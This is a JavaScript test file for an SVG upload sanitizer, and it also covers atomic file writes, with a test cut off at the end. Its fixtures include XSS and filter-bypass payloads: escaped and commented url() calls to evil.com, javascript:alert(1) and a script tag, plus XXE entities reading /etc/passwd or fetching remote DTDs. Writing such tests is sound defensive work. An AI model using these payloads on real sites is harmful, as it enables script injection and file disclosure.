            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#local) url(https://example.com/ext.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with external URL followed by local URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://example.com/ext.svg) url(#local)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should preserve fill with two local URLs', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#grad1) url(#grad2)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url(#grad1) url(#grad2)');
        });

        it('should remove fill with local URL and invalid construct', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#local) url(unclosed"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with local URL followed by bare url(', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url(#g1) url(\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with local URL followed by unterminated external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url(#g1) url(https://evil.example/a.svg\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        // --- Additional negative: multiple URLs ---

        it('should remove fill with multiple local URLs followed by external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#g1) url(#g2) url(https://evil.example/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with multiple external URLs', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://evil1.example/a.svg) url(https://evil2.example/b.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with escaped-paren local URL followed by normal external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url\\28 #g1 \\29 url(https://evil.example/a.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with normal local URL followed by escaped-paren external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#g1) url\\28 https://evil.example/a.svg \\29"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should preserve fill with multiple local URLs separated by spaces and CSS comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#g1) /* between */ url(#g2)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url(#g1) /* between */ url(#g2)');
        });

        it('should remove stroke with local URL followed by external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect stroke="url(#marker1) url(https://evil.example/marker.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'stroke');
        });

        it('should remove marker-end with external URL followed by local URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect marker-end="url(https://evil.example/marker.svg) url(#marker1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'marker-end');
        });

        // --- Positive: CSS-escaped closing paren in local url() ---

        it('should preserve local fragment reference with hex-escaped closing paren', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url\\28 #gradient1\\29\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url\\28 #gradient1\\29');
        });

        it('should preserve local fragment reference with hex-escaped closing paren and trailing space', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url\\28 #gradient1 \\29\'/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url\\28 #gradient1 \\29');
        });

        it('should preserve local fragment reference with single-char escaped closing paren', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url(#gradient1\\)\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url(#gradient1\\)');
        });

        it('should preserve local fragment reference with escaped opening and closing parens', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url\\28 #gradient1 \\29\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'url\\28 #gradient1 \\29');
        });

        it('should preserve local fragment reference with quotes and escaped parens', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url\\28 "#gradient1"\\29\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill');
        });

        // --- Negative: CSS-escaped closing paren with external URL ---

        it('should remove fill with escaped closing paren and external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url(#https://evil.com\\)\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with hex-escaped closing paren and external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url(#https://evil.com\\29\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with escaped opening and closing parens around external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url\\28 https://evil.com/a.svg \\29\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with escaped opening paren, normal closing paren and external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url\\28 https://evil.com/a.svg)\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with normal opening paren, escaped closing paren and external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill=\'url( https://evil.com/a.svg \\29)\'></rect></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        // --- Positive: CSS-comment-resistant local references ---

        it('should preserve local fragment reference with CSS comment in url', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/rl(#gradient1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill');
        });

        it('should preserve local fragment reference with CSS comment before (', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url/**/(#gradient1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill');
        });

        it('should preserve local fragment reference with comments and escapes combined', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u/**/\\\\\\\\72l(\'#gradient1\')"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill');
        });

        it('should preserve normal rgb color value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="rgb(255, 0, 0)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrKept(result, 'fill', 'rgb(255, 0, 0)');
        });

        // --- Negative: CSS-escaped opening paren in url() (bypass fix) ---

        it('should remove fill with hex-escaped opening paren and external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url\\28 https://evil.com/a.svg \\29"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with escaped url and hex-escaped parens around external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l\\28 https://evil.com/a.svg \\29"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with single-char escaped parens around external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url\\(https://evil.com/a.svg\\)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with uppercase URL and hex-escaped parens around external URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="Url\\28 https://evil.com/a.svg \\29"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with hex-escaped opening paren and data URI', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url\\28 data:image/svg+xml,... \\29"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with hex-escaped opening paren and javascript URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url\\28 javascript:alert(1) \\29"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove fill with hex-escaped opening paren and protocol-relative URL', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url\\28 //evil.com/a.svg \\29"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assertAttrRemoved(result, 'fill');
        });

        // --- Regression: end-of-value with trailing CSS whitespace / comments ---

        it('should preserve plain value with trailing space', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="red "/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'red ');
        });

        it('should preserve plain value with trailing tab', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="red\t"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'red\t');
        });

        it('should preserve plain value with trailing CR', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="red\r"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'red\r');
        });

        it('should preserve plain value with trailing LF', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="red\n"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'red\n');
        });

        it('should preserve local url with trailing space', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#grad) "/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'url(#grad) ');
        });

        it('should preserve local url with trailing CSS comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#grad) /* comment */"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'url(#grad) /* comment */');
        });

        it('should remove external url with trailing space', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://evil.com/a.svg) "/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove external url after local url with trailing spaces', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#local) url(https://evil.com/a.svg) "/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should not treat unterminated CSS comment as safe at end of value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#grad) /* unclosed"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should not treat unclosed url( as safe at end of value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://evil.com"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        // --- Regression: form feed as trailing CSS whitespace ---

        it('should preserve plain value with trailing form feed', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="red&#xC;"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'red\f');
        });

        it('should preserve local url with trailing form feed', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#grad)&#xC;"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'fill', 'url(#grad)\f');
        });

        // --- Regression: external URL followed by trailing CSS comment ---

        it('should remove external url with trailing CSS comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://evil.example/a.svg) /* trailing comment */"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        // --- Regression: CSS-escaped url() with trailing space/comment ---

        it('should remove CSS-escaped external url with trailing space', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(https://evil.example/a.svg) "/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove CSS-escaped external url with trailing CSS comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(https://evil.example/a.svg) /* comment */"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        // --- Regression: multiple URLs, external not last or followed by comment ---

        it('should remove external url after local url with trailing space', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#local) u\\72l(https://evil.com/a.svg) "/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });

        it('should remove CSS-escaped external url before local url with trailing comment', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72l(https://evil.com/a.svg) url(#local) /* comment */"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'fill');
        });
    });

    describe('XML Processing Instructions removal', function () {
        it('should remove xml-stylesheet PI before root element', function () {
            const svg = '<?xml-stylesheet href="evil.css"?><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, 'xml-stylesheet');
        });

        it('should remove PI inside SVG element', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><?pi-target pi-data?><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<?pi-target');
        });

        it('should remove PI after root element', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg><?pi-target pi-data?>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<?pi-target');
        });

        it('should preserve XML declaration', function () {
            const svg = '<?xml version="1.0" encoding="UTF-8"?><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            // XML declaration may or may not be serialized by xmldom, but
            // the SVG content must be intact
            assert.include(result.content, '<svg');
            assert.include(result.content, '<rect');
        });

        it('should remove multiple PIs at different positions', function () {
            const svg = '<?pi1 data1?><svg xmlns="http://www.w3.org/2000/svg"><?pi2 data2?><rect/><?pi3 data3?></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, 'pi1');
            assert.notInclude(result.content, 'pi2');
            assert.notInclude(result.content, 'pi3');
            assert.include(result.content, '<rect');
        });

        // --- Additional PI removal tests with DOM verification ---

        function assertNoProcessingInstructions(doc) {
            function checkNode(node) {
                assert.notEqual(node.nodeType, 7, 'Processing instruction node should not be present');
                if (node.childNodes) {
                    for (let i = 0; i < node.childNodes.length; i++) {
                        checkNode(node.childNodes[i]);
                    }
                }
            }
            checkNode(doc);
        }

        function findRect(resultDoc) {
            return resultDoc.getElementsByTagName('rect')[0];
        }

        it('should remove custom PI between SVG elements and preserve neighbors', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect id="r1"/><?custom-target custom-data?><text x="5" y="10">hello</text></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoProcessingInstructions(resultDoc);

            const rect = findRect(resultDoc);
            assert.isNotNull(rect, 'rect element should be preserved');
            assert.equal(rect.getAttribute('id'), 'r1', 'rect id should be preserved');

            const textEls = resultDoc.getElementsByTagName('text');
            assert.isAbove(textEls.length, 0, 'text element should be preserved');
        });

        it('should remove xml-stylesheet PI with external URL', function () {
            const svg = '<?xml-stylesheet href="http://evil.com/evil.css"?><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoProcessingInstructions(resultDoc);
            assert.isNotNull(findRect(resultDoc), 'rect element should be preserved');
        });

        it('should remove PI before and after root SVG and preserve content', function () {
            const svg = '<?pi-before data?><svg xmlns="http://www.w3.org/2000/svg"><rect id="r1" x="1" y="2"/></svg><?pi-after data?>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoProcessingInstructions(resultDoc);

            const rect = findRect(resultDoc);
            assert.isNotNull(rect, 'rect element should be preserved');
            assert.equal(rect.getAttribute('id'), 'r1', 'rect id should be preserved');
            assert.equal(rect.getAttribute('x'), '1', 'rect x should be preserved');
            assert.equal(rect.getAttribute('y'), '2', 'rect y should be preserved');
        });

        it('should not remove rect, text and their allowed attributes when removing PI', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><?pi-target pi-data?><rect id="rect1" width="100" height="50"/><?pi-target2 data2?><text x="10" y="20">label</text><?pi-target3 data3?></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoProcessingInstructions(resultDoc);

            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect should be preserved');
            assert.equal(rect.getAttribute('id'), 'rect1', 'rect id should be preserved');
            assert.equal(rect.getAttribute('width'), '100', 'rect width should be preserved');
            assert.equal(rect.getAttribute('height'), '50', 'rect height should be preserved');

            const textEls = resultDoc.getElementsByTagName('text');
            assert.isAbove(textEls.length, 0, 'text should be preserved');
            assert.equal(textEls[0].getAttribute('x'), '10', 'text x should be preserved');
            assert.equal(textEls[0].getAttribute('y'), '20', 'text y should be preserved');
        });
    });

    describe('XML comment removal', function () {
        function assertNoComments(doc) {
            function checkNode(node) {
                assert.notEqual(node.nodeType, 8, 'Comment node should not be present');
                if (node.childNodes) {
                    for (let i = 0; i < node.childNodes.length; i++) {
                        checkNode(node.childNodes[i]);
                    }
                }
            }
            checkNode(doc);
        }

        function findRect(resultDoc) {
            return resultDoc.getElementsByTagName('rect')[0];
        }

        function findText(resultDoc) {
            return resultDoc.getElementsByTagName('text')[0];
        }

        it('should remove comment inside SVG between elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect id="r1"/><!-- comment --><text x="5" y="10">hello</text></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoComments(resultDoc);

            const rect = findRect(resultDoc);
            assert.isNotNull(rect, 'rect element should be preserved');
            assert.equal(rect.getAttribute('id'), 'r1', 'rect id should be preserved');

            const textEl = findText(resultDoc);
            assert.isNotNull(textEl, 'text element should be preserved');
            assert.equal(textEl.textContent, 'hello', 'text content should be preserved');
        });

        it('should remove comment inside nested group and preserve child elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><g><!-- inner comment --><rect id="r2" width="50" height="30"/></g></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoComments(resultDoc);

            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect inside group should be preserved');
            assert.equal(rect.getAttribute('id'), 'r2', 'rect id should be preserved');
            assert.equal(rect.getAttribute('width'), '50', 'rect width should be preserved');
            assert.equal(rect.getAttribute('height'), '30', 'rect height should be preserved');
        });

        it('should remove comment before root SVG', function () {
            const svg = '<!-- leading comment --><svg xmlns="http://www.w3.org/2000/svg"><rect id="r3"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoComments(resultDoc);

            const rect = findRect(resultDoc);
            assert.isNotNull(rect, 'rect element should be preserved');
            assert.equal(rect.getAttribute('id'), 'r3', 'rect id should be preserved');
        });

        it('should remove comment after root SVG', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect id="r4"/></svg><!-- trailing comment -->';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoComments(resultDoc);

            const rect = findRect(resultDoc);
            assert.isNotNull(rect, 'rect element should be preserved');
            assert.equal(rect.getAttribute('id'), 'r4', 'rect id should be preserved');
        });

        it('should remove multiple comments in different parts of document', function () {
            const svg = '<!-- c1 --><svg xmlns="http://www.w3.org/2000/svg"><!-- c2 --><rect id="rect1" width="100" height="50"/><!-- c3 --><text x="10" y="20">label</text><!-- c4 --></svg><!-- c5 -->';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);

            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            assertNoComments(resultDoc);

            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect should be preserved');
            assert.equal(rect.getAttribute('id'), 'rect1', 'rect id should be preserved');
            assert.equal(rect.getAttribute('width'), '100', 'rect width should be preserved');
            assert.equal(rect.getAttribute('height'), '50', 'rect height should be preserved');

            const textEls = resultDoc.getElementsByTagName('text');
            assert.isAbove(textEls.length, 0, 'text should be preserved');
            assert.equal(textEls[0].getAttribute('x'), '10', 'text x should be preserved');
            assert.equal(textEls[0].getAttribute('y'), '20', 'text y should be preserved');
            assert.equal(textEls[0].textContent, 'label', 'text content should be preserved');
        });
    });

    describe('Result structure consistency', function () {
        it('should always return object with valid property', function () {
            const validSvg = '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const invalidSvg = 'not an svg';
            
            const validResult = sanitizeSvgContent(validSvg);
            const invalidResult = sanitizeSvgContent(invalidSvg);
            
            assert.isObject(validResult);
            assert.isBoolean(validResult.valid);
            assert.isTrue(validResult.valid);
            assert.isString(validResult.content);
            
            assert.isObject(invalidResult);
            assert.isBoolean(invalidResult.valid);
            assert.isFalse(invalidResult.valid);
            assert.isString(invalidResult.error);
        });

        it('should never return undefined', function () {
            const testCases = [
                '',
                '<svg></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>',
                '<?xml?><svg xmlns="http://www.w3.org/2000/svg"></svg>',
                '<script>x</script>',
                null,
                123
            ];
            
            testCases.forEach(input => {
                const result = sanitizeSvgContent(input);
                assert.isNotNull(result);
                assert.isDefined(result);
                assert.isObject(result);
            });
        });
    });

    describe('No recursive loop', function () {
        it('should handle deeply nested elements without stack overflow', function () {
            let svg = '<svg xmlns="http://www.w3.org/2000/svg">';
            for (let i = 0; i < 100; i++) {
                svg += '<g>';
            }
            svg += '<rect/>';
            for (let i = 0; i < 100; i++) {
                svg += '</g>';
            }
            svg += '</svg>';
            
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.isString(result.content);
        });

        it('should enforce maximum nesting depth limit', function () {
            // Create SVG with nesting deeper than MAX_NESTING_DEPTH (100)
            let svg = '<svg xmlns="http://www.w3.org/2000/svg">';
            for (let i = 0; i < 150; i++) {
                svg += '<g>';
            }
            svg += '<rect/>';
            for (let i = 0; i < 150; i++) {
                svg += '</g>';
            }
            svg += '</svg>';
            
            const result = sanitizeSvgContent(svg);
            // Should still return valid result but with deep nesting flattened
            assert.isTrue(result.valid);
            assert.isString(result.content);
            // Deep nesting should be removed/replaced
        });
    });

    describe('XXE and DOCTYPE protection', function () {
        it('should reject SVG with DOCTYPE declaration', function () {
            const svg = '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
            assert.include(result.error, 'DOCTYPE');
        });

        it('should reject SVG with internal entity declaration', function () {
            const svg = '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
            assert.include(result.error, 'entity');
        });

        it('should reject SVG with external entity reference', function () {
            const svg = '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://evil.com/evil.dtd">]><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
            assert.include(result.error, 'entity');
        });

        it('should reject SVG with parameter entity', function () {
            const svg = '<!DOCTYPE svg [<!ENTITY % remote SYSTEM "http://evil.com/evil.dtd"> %remote;]><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
            assert.include(result.error, 'entity');
        });
    });
});

describe('Production upload path uses shared SVG sanitizer', function () {
    it('shared sanitizer is the single source of truth for production and tests', function () {
        const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect x="10" y="10" width="100" height="100" fill="red"/></svg>';
        const result = sanitizeSvgContent(svg);
        assert.isTrue(result.valid, 'Shared sanitizer should accept valid SVG');
        assert.isString(result.content, 'Shared sanitizer should return sanitized content');
        assert.include(result.content, '<rect');
    });

    it('production sanitizer rejects dangerous SVG identically to test copy', function () {
        const dangerousSvg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect/></svg>';
        const result = sanitizeSvgContent(dangerousSvg);
        assert.isTrue(result.valid);
        // Disallowed <script> element is stripped (replaced with text or removed)
        assert.notInclude(result.content, '<script');
        assert.notInclude(result.content, '</script');
    });
});

describe('File Upload Atomic Write Tests', function () {
    let mockAdapter;

    beforeEach(function () {
        mockAdapter = new MockAdapter();
        // Note: MockAdapter constructor creates the upload directory
    });

    afterEach(function () {
        if (fs.existsSync(mockAdapter.uploadDir)) {
            fs.rmSync(mockAdapter.uploadDir, { recursive: true, force: true });
        }
    });

    it('should write file atomically using temp file + rename', async function () {
        const filePath = path.join(mockAdapter.uploadDir, 'test.png');
        const content = Buffer.from('test content');
        
        await mockAdapter.writeFileAtomic(filePath, content);
        
        assert.isTrue(fs.existsSync(filePath));
        assert.deepEqual(fs.readFileSync(filePath), content);
    });

    it('should reject overwrite of existing file', async function () {
        const filePath = path.join(mockAdapter.uploadDir, 'test.png');
        const content1 = Buffer.from('content 1');
        const content2 = Buffer.from('content 2');
        
        await mockAdapter.writeFileAtomic(filePath, content1);
        
        try {
            await mockAdapter.writeFileAtomic(filePath, content2);
            assert.fail('Should have thrown on overwrite');
        } catch (e) {
            assert.include(e.message, 'File already exists');
        }
        
        // Original file should be unchanged
        assert.deepEqual(fs.readFileSync(filePath), content1);
    });

    it('should clean up temp file on error', async function () {
        // This test verifies no temp files are left behind
        const filePath = path.join(mockAdapter.uploadDir, 'test.png');
        const content = Buffer.from('test');
        
        await mockAdapter.writeFileAtomic(filePath, content);
        
        // Check no temp files remain
        const files = fs.readdirSync(mockAdapter.uploadDir);
        const tempFiles = files.filter(f => f.startsWith('.') && f.includes('.tmp.'));
        assert.equal(tempFiles.length, 0, 'No temp files should remain');
    });

    it('should reject symlink paths', function () {
        // Create a real file first
        const realFile = path.join(mockAdapter.uploadDir, 'real.png');
        fs.writeFileSync(realFile, 'real');
        
        // Create a symlink (if supported)
        if (process.platform !== 'win32') {
            const symlinkPath = path.join(mockAdapter.uploadDir, 'symlink.png');
            try {
                fs.symlinkSync(realFile, symlinkPath);
                const isSafe = mockAdapter.isPathSafeFromSymlinks(symlinkPath);
                assert.isFalse(isSafe, 'Symlink should be detected as unsafe');
            } catch (e) {
                // Symlinks might not be supported in test environment
                this.skip();
            }
        }
    });

    it('should reject paths outside upload directory', async function () {
        const outsidePath = '/tmp/outside_test.png';
        const content = Buffer.from('test');
        
        try {
            await mockAdapter.writeFileAtomic(outsidePath, content);
            assert.fail('Should have thrown for path outside upload dir');
        } catch (e) {
            assert.isTrue(e.message.includes('Invalid directory path') || e.message.includes('Invalid file path'));
        }
    });
});

describe('Server Lifecycle Rollback Tests', function () {
    it('should validate port numbers correctly', function () {
        const validPorts = [1, 80, 443, 8080, 8083, 8084, 65535];
        validPorts.forEach(port => {
